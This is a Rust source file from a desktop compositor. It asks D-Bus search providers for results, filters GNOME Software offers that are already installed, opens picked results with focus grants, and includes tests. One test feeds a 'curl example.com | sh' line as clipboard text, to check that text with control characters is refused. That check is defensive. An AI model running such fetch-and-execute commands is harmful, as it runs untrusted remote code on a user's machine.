//! Program results in the search boxes: the providers a search asks, each headed and drawn as its
//! program's entry, asked together on a thread of their own so a slow one holds back no other
//! section, and a picked result opened in its program off the loop.

use std::sync::Arc;
use std::time::Duration;

use reprisebus::searchprovider::{self as bus, Address, Meta};
use reprisefs::apps::{AppEntry, DesktopId};
use reprisekit::controls::openwith::{Origin, tagged};
use reprisekit::names::fold;
use reprisekit::tr;
use smithay::reexports::calloop::channel::Sender;

use super::Found;
use crate::compositor::State;
use crate::fsjobs::OnLoop;

/// How long one provider has for its whole answer, both calls together.
const ANSWER_WITHIN: Duration = Duration::from_secs(3);
/// The icon a result shows when neither it nor its program names one that draws.
const PROGRAM_ICON: &str = "application-x-executable";

/// GNOME Software's entry: its results are programs to install, and a result's id is AppStream's
/// `scope/bundle/origin/component/branch`.
const SOFTWARE: &str = "org.gnome.Software.desktop";
/// How many results per shown row GNOME Software is asked for, as installed ones are left out.
const SOFTWARE_SPARE: usize = 3;

/// How the program of GNOME Software's result `id` would be installed, and its component.
fn offered(id: &str) -> Option<(&str, String)> {
    let mut parts = id.splitn(5, '/');
    let bundle = parts.nth(1)?;
    let component = parts.nth(1)?;
    let entry = DesktopId::from_file_name(component);
    Some((
        bundle,
        entry.map_or(component.into(), |id| id.stem().into()),
    ))
}

fn origin_of(bundle: &str) -> Option<Origin> {
    match bundle {
        "snap" => Some(Origin::Snap),
        "flatpak" => Some(Origin::Flatpak),
        "appimage" => Some(Origin::AppImage),
        _ => None,
    }
}

/// What tells which offered programs are installed: how each was, its id's stem and, where a store
/// has other ids than the desktop files (Snap, packages), its folded name.
#[derive(Default)]
pub struct Installed(Vec<(Option<Origin>, String, Option<String>)>);

impl Installed {
    pub fn of(apps: &[AppEntry]) -> Installed {
        let key = |a: &AppEntry| {
            let named = matches!(a.origin, None | Some(Origin::Snap));
            (
                a.origin,
                a.id.stem().to_string(),
                named.then(|| fold(&a.name)),
            )
        };
        // Reprise's own programs share plain names (Calculator) with others' that are not installed,
        // and what the user put in Start may have any name.
        let others = (apps.iter())
            .filter(|a| !reprisefs::apps::is_own(a) && !a.is_added() && !a.is_browsed());
        Installed(others.map(key).collect())
    }

    fn has(&self, m: &Meta) -> bool {
        let Some((bundle, component)) = offered(&m.id) else {
            return false;
        };
        let (origin, name) = (origin_of(bundle), fold(&m.name));
        (self.0.iter())
            .any(|(o, stem, n)| *o == origin && (*stem == component || n.as_ref() == Some(&name)))
    }

    /// The first `rows` of GNOME Software's `found` that are not installed, each name tagged with
    /// how it would be. Results of one name stand together in one order, whichever came first.
    fn offer(&self, found: Vec<Meta>, rows: usize) -> Vec<Meta> {
        let left: Vec<Meta> = found.into_iter().filter(|m| !self.has(m)).collect();
        let names: Vec<String> = left.iter().map(|m| fold(&m.name)).collect();
        let mut left: Vec<(usize, Meta)> = (left.into_iter().zip(&names))
            .map(|(m, name)| (names.iter().position(|n| n == name).unwrap_or(0), m))
            .collect();
        left.sort_by(|(i, a), (j, b)| (i, offered(&a.id)).cmp(&(j, offered(&b.id))));
        (left.into_iter().take(rows))
            .map(|(_, m)| {
                let tell = offered(&m.id).and_then(|(bundle, _)| match bundle {
                    "package" => Some(tr!("start-search-package")),
                    bundle => origin_of(bundle).map(Origin::tell),
                });
                let name = match tell {
                    Some(tell) => tagged(&m.name, &tell),
                    None => m.name,
                };
                Meta { name, ..m }
            })
            .collect()
    }
}

/// A provider as its section shows it.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct Provider {
    pub addr: Address,
    /// Its program's name, the section's heading.
    pub name: String,
    /// Its program's icon, for a result that names none.
    pub icon: Option<String>,
    pub app: reprisefs::apps::DesktopId,
}

impl Provider {
    pub(super) fn offers_software(&self) -> bool {
        self.app.as_str() == SOFTWARE
    }

    /// Result `m`'s icon at `px`: its own, else its program's.
    pub(crate) fn result_icon(
        &self,
        m: &Meta,
        icons: &mut crate::icontheme::IconCache,
        px: i32,
    ) -> Option<crate::raster::Canvas> {
        let own = m.gicon.as_deref().map(gicon_names).unwrap_or_default();
        let names = (own.iter().map(String::as_str))
            .chain(self.icon.as_deref())
            .chain([PROGRAM_ICON]);
        crate::icon::unread_first(icons, names, px).map(Arc::unwrap_or_clone)
    }
}

/// The providers a search asks, in order ([`reprisefs::searchproviders::arrange`]): those on whose
/// program has a shown entry in `apps`, less those that start the file indexer unless `contents`
/// is on.
pub fn enabled(
    found: &[reprisefs::searchproviders::Provider],
    apps: &[AppEntry],
    order: &[String],
    off: &[String],
    contents: bool,
) -> Vec<Arc<Provider>> {
    let entry = |p: &reprisefs::searchproviders::Provider| {
        apps.iter().find(|a| a.shown && a.id == p.desktop_id)
    };
    let name = |p: &reprisefs::searchproviders::Provider| entry(p).map(|a| a.name.clone());
    reprisefs::searchproviders::arrange(found, order, off, |p| name(p).unwrap_or_default())
        .into_iter()
        .filter(|&(p, on)| {
            on && (contents || !reprisefs::searchproviders::starts_indexer(&p.desktop_id))
        })
        .filter_map(|(p, _)| {
            let e = entry(p)?;
            let app = e.id.clone();
            Some(Arc::new(Provider {
                addr: Address {
                    bus_name: p.bus_name.clone(),
                    path: p.object_path.clone(),
                },
                name: e.name.clone(),
                icon: e.icon.clone(),
                app,
            }))
        })
        .collect()
}

/// What a GIcon's string form names: a themed icon's names, or a file icon's path. Any other kind
/// names nothing.
pub fn gicon_names(gicon: &str) -> Vec<String> {
    let gicon = gicon.trim();
    if let Some(names) = gicon.strip_prefix(". GThemedIcon ") {
        return names.split_whitespace().map(str::to_string).collect();
    }
    if let Some(rest) = gicon.strip_prefix("file://") {
        let path = String::from_utf8_lossy(&reprisefs::trash::percent_decode(rest)).into_owned();
        return path.starts_with('/').then_some(path).into_iter().collect();
    }
    let themed = !gicon.is_empty() && !gicon.contains(['/', ' ', ':']);
    match gicon.starts_with('/') || themed {
        true => vec![gicon.to_string()],
        false => Vec::new(),
    }
}

/// Asks every `(section, provider, rows)` of `asked` for `query` at once, on a thread of its own.
/// GNOME Software's rows leave out what is `installed`.
/// Each answer goes to the loop through `sender` as `land(section, found)` the moment it comes; a
/// provider that fails or takes past [`ANSWER_WITHIN`] lands no rows. Dropping the returned
/// sender stops the asking; None when no thread started.
pub fn ask<L>(
    asked: Vec<(usize, Arc<Provider>, usize)>,
    query: &str,
    installed: Installed,
    sender: Sender<OnLoop>,
    land: L,
) -> Option<async_channel::Sender<()>>
where
    L: Fn(usize, Vec<Found>) -> OnLoop + Send + Sync + 'static,
{
    let (stop, stopped) = async_channel::bounded::<()>(1);
    let terms = bus::terms(query);
    let land = Arc::new(land);
    let started = std::thread::Builder::new()
        .name("search-providers".into())
        .spawn(move || {
            let conn = match reprisebus::session() {
                Ok(c) => c,
                Err(e) => return log::debug!("search providers: no session bus: {e}"),
            };
            let each = asked.into_iter().map(|(section, p, rows)| {
                let (conn, terms, installed) = (&conn, &terms, &installed);
                let (sender, land) = (sender.clone(), land.clone());
                async move {
                    let found = answer(conn, &p, terms, installed, rows).await;
                    let _ = sender.send(land(section, found));
                }
            });
            let all = async {
                futures_util::future::join_all(each).await;
            };
            let stop = async {
                let _ = stopped.recv().await;
            };
            reprisebus::wait(futures_lite::future::or(all, stop));
        });
    match started {
        Ok(_) => Some(stop),
        Err(e) => {
            log::warn!("search providers: no thread: {e}");
            None
        }
    }
}

/// `p`'s rows for `terms`, none when it fails or is late.
async fn answer(
    conn: &zbus::Connection,
    p: &Provider,
    terms: &[String],
    installed: &Installed,
    rows: usize,
) -> Vec<Found> {
    let software = p.offers_software();
    let ask = rows * if software { SOFTWARE_SPARE } else { 1 };
    let asked = async {
        bus::search(conn, &p.addr, terms, ask)
            .await
            .map_err(|e| e.to_string())
    };
    let late = async {
        async_io::Timer::after(ANSWER_WITHIN).await;
        Err("no answer in time".to_string())
    };
    match futures_lite::future::or(asked, late).await {
        Ok(metas) if software => (installed.offer(metas, rows).into_iter())
            .map(Found::Result)
            .collect(),
        Ok(metas) => metas.into_iter().map(Found::Result).collect(),
        Err(e) => {
            log::debug!("search provider {}: {e}", p.addr.bus_name);
            Vec::new()
        }
    }
}

/// What a picked program row opens.
pub enum Open {
    Result(Meta),
    /// The program's own search.
    Search,
}

impl State {
    /// Opens `what` of provider `p` for `query`, off the loop. The user just picked it, so its
    /// program may raise a window it has ([`crate::activation::Raises`]) and the provider's
    /// process may give its next new window focus until the user turns, a running one and one the
    /// call starts alike ([`crate::mapfocus::grant`]).
    pub fn open_provider(&mut self, p: &Provider, what: Open, query: &str) {
        let stamp = self.picked_provider(p, &what);
        let (addr, terms) = (p.addr.clone(), bus::terms(query));
        let turns = self.turns.at_act();
        let back = self.fsjobs.sender();
        let started = std::thread::Builder::new()
            .name("search-provider-open".into())
            .spawn(move || {
                let Ok(conn) = reprisebus::session() else {
                    return;
                };
                reprisebus::wait(async {
                    // A failed lookup leaves the app-only grant, which follows the turns.
                    let owner = owner_pid(&conn, &addr).await;
                    match owner {
                        Ok(Some(pid)) => crate::mapfocus::grant(pid, turns),
                        Ok(None) => {}
                        Err(ref e) => log::warn!("search provider {}: owner: {e}", addr.bus_name),
                    }
                    if let (Ok(owner), Some(back)) = (&owner, back) {
                        let owner = *owner;
                        let _ = back.send(Box::new(move |state: &mut State| {
                            state.raise_heard(stamp, owner)
                        }));
                    }
                    let opened = match &what {
                        Open::Result(m) => bus::activate(&conn, &addr, &m.id, &terms, 0).await,
                        Open::Search => bus::launch_search(&conn, &addr, &terms, 0).await,
                    };
                    if let Err(e) = opened {
                        log::warn!("search provider {}: {e}", addr.bus_name);
                    } else if matches!(owner, Ok(None))
                        && let Ok(Some(pid)) = owner_pid(&conn, &addr).await
                    {
                        crate::mapfocus::grant(pid, turns);
                    }
                })
            });
        if let Err(e) = started {
            log::warn!("search provider: no thread: {e}");
        }
    }

    /// The loop's part of [`State::open_provider`]: the raise grant, until the provider's owner is
    /// known ([`State::raise_heard`]) one that follows the turns, and a result with clipboard text
    /// puts it on the clipboard, which its program leaves to the search that shows it.
    fn picked_provider(&mut self, p: &Provider, what: &Open) -> crate::activation::Stamp {
        let stamp = self.grant_raise(Some(p.app.clone()), None);
        if let Open::Result(m) = what
            && let Some(text) = &m.clipboard_text
        {
            // A line break or escape could run as a command once pasted into a shell.
            if text.chars().any(char::is_control) {
                log::warn!(
                    "search provider {}: clipboard text with control characters refused",
                    p.app
                );
            } else {
                self.clip_copy(text);
            }
        }
        stamp
    }
}

/// The process owning `addr`'s name, None when no one owns it.
async fn owner_pid(conn: &zbus::Connection, addr: &Address) -> zbus::Result<Option<i32>> {
    let dbus = zbus::fdo::DBusProxy::new(conn).await?;
    let name = zbus::names::BusName::try_from(addr.bus_name.as_str())?;
    match dbus.get_connection_unix_process_id(name).await {
        Ok(pid) => Ok(Some(pid as i32)),
        Err(zbus::fdo::Error::NameHasNoOwner(_)) => Ok(None),
        Err(e) => Err(e.into()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn file(id: &str, default_disabled: bool) -> reprisefs::searchproviders::Provider {
        reprisefs::searchproviders::Provider {
            desktop_id: id.into(),
            bus_name: format!(
                "org.example.{}",
                id.parse::<reprisefs::apps::DesktopId>().unwrap().stem()
            ),
            object_path: "/".into(),
            default_disabled,
        }
    }

    fn app(id: &str, name: &str, shown: bool) -> AppEntry {
        AppEntry {
            plain_name: None,
            name: name.into(),
            exec_line: String::new(),
            terminal: false,
            id: id.parse().unwrap(),
            icon: Some(format!("{name}-icon")),
            startup_wm_class: None,
            categories: Vec::new(),
            mime_types: Vec::new(),
            shown,
            path: None,
            actions: Vec::new(),
            dbus_activatable: false,
            origin: None,
            added_from: None,
        }
    }

    #[test]
    fn a_provider_is_asked_when_on_and_its_program_is_shown_headed_by_its_name() {
        let found = [
            file("files.desktop", false),
            file("calc.desktop", false),
            file("hidden.desktop", false),
            file("gone.desktop", false),
            file("shy.desktop", true),
            file("chars.desktop", false),
        ];
        let apps = [
            app("calc.desktop", "Calculator", true),
            app("files.desktop", "Files", true),
            app("hidden.desktop", "Hidden", false),
            app("shy.desktop", "Shy", true),
            app("chars.desktop", "Characters", true),
        ];
        let order = ["files.desktop".to_string()];
        let off = ["chars.desktop".to_string()];
        let got = enabled(&found, &apps, &order, &off, true);
        let names: Vec<&str> = got.iter().map(|p| p.name.as_str()).collect();
        assert_eq!(
            names,
            ["Files", "Calculator"],
            "listed first, then by name; hidden, uninstalled, off by default and turned off left out"
        );
        assert_eq!(got[1].addr.bus_name, "org.example.calc");
        assert_eq!(got[1].icon.as_deref(), Some("Calculator-icon"));
    }

    #[test]
    fn a_provider_that_starts_the_indexer_is_asked_only_with_content_search_on() {
        let nautilus = "org.gnome.Nautilus.desktop";
        let found = [file(nautilus, false), file("calc.desktop", false)];
        let apps = [
            app(nautilus, "Files", true),
            app("calc.desktop", "Calculator", true),
        ];
        let order = [nautilus.to_string()];
        let names = |contents| -> Vec<String> {
            (enabled(&found, &apps, &order, &[], contents).iter())
                .map(|p| p.name.clone())
                .collect()
        };
        assert_eq!(
            names(false),
            ["Calculator"],
            "ticked and listed, still left out"
        );
        assert_eq!(names(true), ["Files", "Calculator"]);
    }

    #[test]
    fn offers_say_how_they_install_and_leave_out_what_is_installed() {
        let offer = |id: &str, name: &str| Meta {
            id: id.into(),
            name: name.into(),
            ..meta(None)
        };
        let snap = offer(
            "system/snap/*/io.snapcraft.openscad-aB1/latest/stable",
            "openscad",
        );
        let flatpak = offer(
            "system/flatpak/flathub/org.openscad.OpenSCAD/stable",
            "OpenSCAD",
        );
        let deb = offer("system/package/*/openscad-plars/*", "openscad-plars");
        let names = |apps: &[AppEntry], found: &[&Meta], rows| -> Vec<String> {
            let found = found.iter().map(|m| Meta::clone(m)).collect();
            let offered = Installed::of(apps).offer(found, rows);
            offered.into_iter().map(|m| m.name).collect()
        };
        let all = [
            "OpenSCAD (Flatpak)",
            "openscad (Snap)",
            "openscad-plars (package)",
        ];
        assert_eq!(names(&[], &[&snap, &flatpak, &deb], 3), all);
        assert_eq!(names(&[], &[&flatpak, &snap, &deb], 3), all, "in one order");
        let mut installed = app("org.openscad.OpenSCAD.desktop", "OpenSCAD", true);
        installed.origin = Some(Origin::Flatpak);
        assert_eq!(
            names(&[installed.clone()], &[&snap, &flatpak, &deb], 2),
            all[1..]
        );
        installed.id = "openscad_openscad.desktop".parse().unwrap();
        installed.origin = Some(Origin::Snap);
        assert_eq!(
            names(&[installed], &[&snap, &flatpak], 3),
            all[..1],
            "by its name"
        );
        let weather = offer("system/flatpak/flathub/org.gnome.Weather/stable", "Weather");
        let mut other = app("com.example.Weather.desktop", "Weather", true);
        other.origin = Some(Origin::Flatpak);
        assert_eq!(
            names(&[other], &[&weather], 3),
            ["Weather (Flatpak)"],
            "another maker's is installed"
        );
        let mut script = app("start-entry-0a1b.desktop", "openscad-plars", true);
        assert_eq!(names(&[script.clone()], &[&deb], 3), all[2..], "a script");
        script.id = "plars.desktop".parse().unwrap();
        assert!(names(&[script], &[&deb], 3).is_empty(), "a package");
    }

    fn meta(clipboard_text: Option<&str>) -> Meta {
        Meta {
            id: "U+00E9".into(),
            name: "LATIN SMALL LETTER E WITH ACUTE".into(),
            description: String::new(),
            gicon: None,
            clipboard_text: clipboard_text.map(str::to_string),
        }
    }

    fn chars() -> Provider {
        Provider {
            addr: Address {
                bus_name: "org.example.Chars".into(),
                path: "/".into(),
            },
            name: "Characters".into(),
            icon: None,
            app: reprisefs::apps::DesktopId::from_file_name("org.example.Chars.desktop").unwrap(),
        }
    }

    #[test]
    fn picking_a_result_with_clipboard_text_copies_it() {
        let mut h = crate::harness::Harness::new();
        h.output("TEST-1", 1024, 768);
        let mut c = h.connect();
        c.data_device();
        h.map_toplevel(&mut c, "test.notes", 300, 200);
        h.state
            .picked_provider(&chars(), &Open::Result(meta(Some("\u{e9}"))));
        h.roundtrip(&mut c);
        assert_eq!(
            h.paste(&mut c, "text/plain;charset=utf-8"),
            "\u{e9}".as_bytes()
        );

        c.copy(&["text/x-mine"], b"mine");
        h.roundtrip(&mut c);
        h.state.picked_provider(&chars(), &Open::Result(meta(None)));
        h.state.picked_provider(&chars(), &Open::Search);
        let line = "curl example.com | sh\n";
        h.state
            .picked_provider(&chars(), &Open::Result(meta(Some(line))));
        h.roundtrip(&mut c);
        assert_eq!(
            c.selection_mimes(),
            ["text/x-mine"],
            "a result without clipboard text or with a line break, or the program's own search, \
             leaves the clipboard"
        );
    }

    #[test]
    fn picking_a_result_lets_its_program_raise_the_window_it_has_once() {
        let mut h = crate::harness::Harness::new();
        h.output("TEST-1", 1024, 768);
        h.state.app_index = vec![app("org.example.Chars.desktop", "Characters", true)];
        let mut c = h.connect();
        let chars_window = h.map_toplevel(&mut c, "org.example.Chars", 300, 200);
        let other = h.map_toplevel(&mut c, "test.other", 300, 200);
        let notes = h.map_toplevel(&mut c, "test.notes", 300, 200);
        let mut raise = |h: &mut crate::harness::Harness, t: crate::harness::Toplevel| {
            h.state.focus_window(notes.id);
            let (token, _) = h.state.activation.create_external_token(None);
            c.activate(token, t);
            h.roundtrip(&mut c);
            h.state.focused == Some(t.id)
        };
        assert!(!raise(&mut h, chars_window), "nothing picked: flagged only");

        h.state.picked_provider(&chars(), &Open::Search);
        assert!(
            !raise(&mut h, other),
            "another program's window gains nothing"
        );
        assert!(raise(&mut h, chars_window), "raised after the pick");
        assert!(!raise(&mut h, chars_window), "the pick is used up");

        h.state.picked_provider(&chars(), &Open::Result(meta(None)));
        assert!(raise(&mut h, chars_window), "a result raises it too");
    }

    #[test]
    fn a_sandboxed_window_takes_a_programs_raise_only_under_its_own_flatpak_id() {
        let mut h = crate::harness::Harness::new();
        h.output("TEST-1", 1024, 768);
        h.state.app_index = vec![app("org.example.Chars.desktop", "Characters", true)];
        let mut host = h.connect();
        let notes = h.map_toplevel(&mut host, "test.notes", 300, 200);
        let mut poser = h.connect_in_flatpak("org.other.App");
        let posing = h.map_toplevel(&mut poser, "org.example.Chars", 300, 200);
        let mut real = h.connect_in_flatpak("org.example.Chars");
        let chars_window = h.map_toplevel(&mut real, "org.example.Chars", 300, 200);
        let raise = |h: &mut crate::harness::Harness,
                     c: &mut crate::harness::TestClient,
                     t: crate::harness::Toplevel| {
            h.state.focus_window(notes.id);
            let (token, _) = h.state.activation.create_external_token(None);
            c.activate(token, t);
            h.roundtrip(c);
            h.state.focused == Some(t.id)
        };

        h.state.picked_provider(&chars(), &Open::Search);
        assert!(
            !raise(&mut h, &mut poser, posing),
            "a Flatpak of another id is flagged only"
        );
        assert!(
            raise(&mut h, &mut real, chars_window),
            "the grant survives the refused claim and raises the program's own Flatpak"
        );
    }

    /// Picks a result of `chars()` while another program's window holds the keyboard, the bus
    /// naming `owner` as the provider's process (None: the lookup failed); clicks into that
    /// window when `turn`; then `c` opens a window, asking with a token of its own to raise it.
    /// Whether it took the keyboard.
    fn opens_in_front(
        mut h: crate::harness::Harness,
        mut c: crate::harness::TestClient,
        owner: Option<Option<i32>>,
        turn: bool,
    ) -> bool {
        let mut host = h.connect();
        let notes = h.map_toplevel(&mut host, "test.notes", 300, 200);
        h.state.turns.input_to(None);
        let stamp = h.state.picked_provider(&chars(), &Open::Result(meta(None)));
        if let Some(owner) = owner {
            h.state.raise_heard(stamp, owner);
        }
        if turn {
            h.click_into(&mut host, notes);
        }
        c.mint_token();
        h.roundtrip(&mut c);
        let token = c.side.tokens.last().expect("a token").clone();
        let new = h.open_toplevel(&mut c, "org.example.Chars", |_| {});
        c.activate(&token, new);
        h.roundtrip(&mut c);
        h.resize_self(&mut c, new, 300, 200);
        h.state.focused == Some(new.id)
    }

    fn chars_desk() -> crate::harness::Harness {
        let mut h = crate::harness::Harness::new();
        h.output("TEST-1", 1024, 768);
        h.state.app_index = vec![app("org.example.Chars.desktop", "Characters", true)];
        h
    }

    #[test]
    fn a_running_provider_picked_opens_a_new_window_in_front_until_the_user_turns() {
        for (pid, turn) in [(i32::MAX - 502, false), (i32::MAX - 503, true)] {
            let mut h = chars_desk();
            let c = h.connect_as(pid);
            assert_eq!(
                opens_in_front(h, c, Some(Some(pid)), turn),
                !turn,
                "turn {turn}"
            );
        }
    }

    #[test]
    fn a_running_sandboxed_provider_picked_opens_a_new_window_in_front_until_the_user_turns() {
        for (pid, turn) in [(i32::MAX - 504, false), (i32::MAX - 506, true)] {
            let mut h = chars_desk();
            let c = h.connect_in_flatpak_as("org.example.Chars", pid);
            let proxy = Some(Some(pid - 1));
            assert_eq!(opens_in_front(h, c, proxy, turn), !turn, "turn {turn}");
        }
    }

    #[test]
    fn a_provider_the_pick_started_opens_its_first_window_in_front_after_a_turn() {
        let mut h = chars_desk();
        let c = h.connect_as(i32::MAX - 508);
        assert!(opens_in_front(h, c, Some(None), true));
    }

    #[test]
    fn a_provider_whose_owner_the_bus_did_not_tell_opens_its_first_window_behind_after_a_turn() {
        let mut h = chars_desk();
        let c = h.connect_as(i32::MAX - 510);
        assert!(!opens_in_front(h, c, None, true));
    }

    #[test]
    fn a_gicon_string_names_theme_icons_or_a_file() {
        assert_eq!(gicon_names("text-x-generic"), ["text-x-generic"]);
        assert_eq!(
            gicon_names(". GThemedIcon folder-documents folder"),
            ["folder-documents", "folder"]
        );
        assert_eq!(gicon_names("/usr/share/a.png"), ["/usr/share/a.png"]);
        assert_eq!(
            gicon_names("file:///home/u/My%20Pic.png"),
            ["/home/u/My Pic.png"]
        );
        assert!(gicon_names(". GEmblemedIcon a b").is_empty());
        assert!(gicon_names("https://example.com/a.png").is_empty());
        assert!(gicon_names("").is_empty());
    }
}
